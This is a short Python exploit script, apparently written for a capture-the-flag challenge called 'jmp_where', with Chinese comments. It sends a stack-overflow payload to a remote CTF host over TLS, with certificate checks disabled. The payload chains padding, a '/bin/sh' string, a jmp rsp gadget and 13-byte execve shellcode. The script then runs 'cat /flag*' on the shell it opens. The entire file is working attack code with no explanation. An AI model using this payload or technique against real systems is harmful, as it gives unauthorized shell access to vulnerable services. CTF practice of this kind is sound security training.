#!/usr/bin/env python3
# jmp_where 远程打靶 —— 宿主机直连（标准库），ret2shellcode (NX 关, jmp rsp)
import socket, ssl, time, struct, sys

host = "pfsmxmnvzh65wsrjyvekgbwndi.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997

jmp_rsp = 0x400703
# 13-byte push-free execve("/bin/sh", 0, 0)
shellcode = b"\x48\x8d\x7c\x24\xf0\x31\xf6\x31\xd2\xb0\x3b\x0f\x05"  # lea rdi,[rsp-0x10]; xor esi,esi; xor edx,edx; mov al,0x3b; syscall

def p64(x): return struct.pack("<Q", x)

payload  = b'A'*16 + b'/bin/sh\x00' + p64(jmp_rsp) + shellcode
payload  = payload.ljust(51, b'\x90')

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)
s.settimeout(5)

s.sendall(payload)                  # read(0,buf,0x33) 读满 51 字节
time.sleep(0.5)
s.sendall(b"cat /flag* 2>&1; echo DONE\n")
time.sleep(1)
out = b""
s.settimeout(2)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
sys.stdout.buffer.write(b"=== OUTPUT ===\n" + out + b"\n")
s.close()
